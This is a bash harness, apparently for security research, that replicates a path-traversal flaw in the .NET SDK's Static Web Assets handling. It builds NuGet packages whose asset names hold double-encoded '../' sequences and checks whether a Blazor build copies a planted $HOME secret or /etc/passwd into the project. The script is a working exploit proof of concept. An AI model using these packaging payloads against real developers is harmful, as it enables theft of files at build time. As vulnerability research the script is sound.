#!/usr/bin/env bash
# E161 R1 — .NET SDK Static Web Assets task-item re-decode.
# ONE-FACTOR DIFFERENTIAL (inert): the number of encoded '..' groups in the asset name, and
# therefore whether the resolved copy SOURCE is (a) the package's own file [control],
# (b) exactly 7 levels up = $HOME [packet's published shape, replication],
# (c) 14 levels up = '/' then an absolute descent [R1 push: precondition removed].
# Everything else identical: same SDK, same pack, same package layout, same client, same build.
set -uo pipefail
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
export PATH="$HOME/e161-sdk:$PATH"
DN="$HOME/e161-sdk/dotnet"

FIX="$(cd "$(dirname "$0")" && pwd)"
W=/tmp/e161-r1
rm -rf "$W"; mkdir -p "$W/feed"
unset NUGET_PACKAGES   # default $HOME/.nuget/packages -> 7 groups up from native/ == $HOME
SDK=11.0.101
TFM=net11.0

echo "### E161 R1 differential"
echo "utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "host=$(uname -srm)"
"$DN" --list-sdks
echo "SDK_PINNED=$SDK"
echo

# ---- markers the attack will try to steal -------------------------------------------------
MARK_A="E161-SECRET-MARKER-A-$(date +%s)-$RANDOM"
printf '%s\n' "$MARK_A" > "$HOME/E161-SECRET-A.txt"
ls -l "$HOME/E161-SECRET-A.txt"
echo "MARK_A=$MARK_A"
echo

# ---- encoded traversal groups -------------------------------------------------------------
# 2 layers: %252e%252e%252f  -> after the SWA boundaries each decodes to '../'
G2='%252e%252e%252f'
# 7 groups = the packet's published depth ($HOME with the default cache layout)
SEVEN=""; for i in $(seq 7); do SEVEN="$SEVEN$G2"; done
# 14 groups = guaranteed to reach '/' from any realistic cache depth ('..' at '/' is '/')
FOURTEEN=""; for i in $(seq 14); do FOURTEEN="$FOURTEEN$G2"; done
ABSHOME="$(printf '%s' "${HOME#/}" | sed 's|/|%2f|g')%2fE161-SECRET-A.txt"   # 14 groups clamp at '/', so descend from '/' to $HOME

echo "G2=$G2"
echo "SEVEN_GROUPS_LEN=${#SEVEN}  FOURTEEN_GROUPS_LEN=${#FOURTEEN}"
echo

mkclient () { # $1=dir $2=pkgid $3=extra PackageReference lines
  mkdir -p "$1"
  cat > "$1/global.json" <<J
{ "sdk": { "version": "$SDK", "rollForward": "disable" } }
J
  cat > "$1/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="lab" value="$W/feed" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
  cat > "$1/${4}.csproj" <<C
<Project Sdk="Microsoft.NET.Sdk.BlazorWebAssembly">
  <PropertyGroup><TargetFramework>$TFM</TargetFramework><ImplicitUsings>enable</ImplicitUsings><Nullable>enable</Nullable><NoDefaultLaunchSettingsFile>true</NoDefaultLaunchSettingsFile></PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Microsoft.AspNetCore.Components.WebAssembly" Version="11.0.1" />
    $3
  </ItemGroup>
  <Target Name="ProbeX" AfterTargets="_ResolveWasmOutputs">
    <Message Importance="high" Text="PROBE CAND id=[%(_WasmFrameworkCandidates.Identity)] rel=[%(_WasmFrameworkCandidates.RelativePath)]" />
    <Message Importance="high" Text="PROBE FW   id=[%(_WasmFrameworkAssets.Identity)] rel=[%(_WasmFrameworkAssets.RelativePath)] len=[%(_WasmFrameworkAssets.FileLength)]" />
    <Message Importance="high" Text="PROBE MAT  id=[%(_WasmMaterializedFrameworkAssets.Identity)] rel=[%(_WasmMaterializedFrameworkAssets.RelativePath)]" />
  </Target>
</Project>
C
  cat > "$1/Program.cs" <<'P'
using Microsoft.AspNetCore.Components.WebAssembly.Hosting;
var builder = WebAssemblyHostBuilder.CreateDefault(args);
await builder.Build().RunAsync();
P
}

run_variant () { # $1=tag $2=asset-name $3=expected-source-description
  local tag="$1" name="$2" exp="$3"
  local R="$W/run-$tag"
  rm -rf "$R"; mkdir -p "$R"

  python3 "$FIX/mkpkg.py" "$W/feed/Lab.$tag.1.0.0.nupkg" "Lab.$tag" 1.0.0 false None \
      "runtimes/browser-wasm/native/$name=$FIX/payload.txt" >/dev/null
  python3 "$FIX/mkwrap.py" "$W/feed/Lab.Wrap$tag.1.0.0.nupkg" "Lab.Wrap$tag" 1.0.0 "Lab.$tag" 1.0.0 "$TFM" >/dev/null

  mkclient "$R" "Lab.$tag" "<PackageReference Include=\"Lab.Wrap$tag\" Version=\"1.0.0\" />" "Client"
  ( cd "$R" && "$DN" build -nodeReuse:false -v:n > "$R/build.log" 2>&1 ); local rc=$?

  echo "--- VARIANT $tag -------------------------------------------------------------"
  echo "asset_entry_name = runtimes/browser-wasm/native/$name"
  echo "expected_source  = $exp"
  echo "build_rc=$rc"
  grep -h "PROBE \(CAND\|FW\|MAT\)" "$R/build.log" | sed 's/^ *//'
  echo "copy_lines:"
  grep -h "Copying file from" "$R/build.log" | sed 's/^ *//' | head -8
  echo "landed:"
  local found=0
  while IFS= read -r p; do
    echo "  $p  ($(stat -c %s "$p" 2>/dev/null) bytes)"
    found=1
  done < <(find "$R" -path '*/fx/*' -type f \( -name '*.txt' -o -name 'passwd' \) 2>/dev/null | sort)
  [ "$found" -eq 0 ] && echo "  (no candidate files under obj/fx *)"
  # did the marker leave the package and land in the project tree?
  local leak=no
  if grep -rql --binary-files=text "$MARK_A" "$R" 2>/dev/null; then leak=yes; fi
  echo "MARKER_PRESENT_IN_PROJECT_TREE=$leak"
  echo "ABS_HOME_SECRET_REACHED=$( [ "$leak" = yes ] && echo yes || echo no )"
  echo
}

echo "### VARIANT CONTROL — plain asset name, source is the package's own file"
run_variant "ctl"   "E161-PLAIN.txt"                    "the package's own file (no traversal)"
echo "### VARIANT V2 — 7 encoded groups (published shape, replication)"
run_variant "v2"    "${SEVEN}E161-SECRET-A.txt"         "<HOME>/E161-SECRET-A.txt"
echo "### VARIANT V3 — 14 encoded groups then absolute descent to the same secret"
run_variant "v3"    "${FOURTEEN}${ABSHOME}"             "/home/runner/E161-SECRET-A.txt"
echo "### VARIANT V4 — 14 encoded groups then /etc/passwd"
run_variant "v4"    "${FOURTEEN}etc%2fpasswd"           "/etc/passwd"

echo "### SUMMARY"
{
  echo "control_leak=see above"
  echo "marker=$MARK_A"
  echo "sdks:"; "$DN" --list-sdks
} 
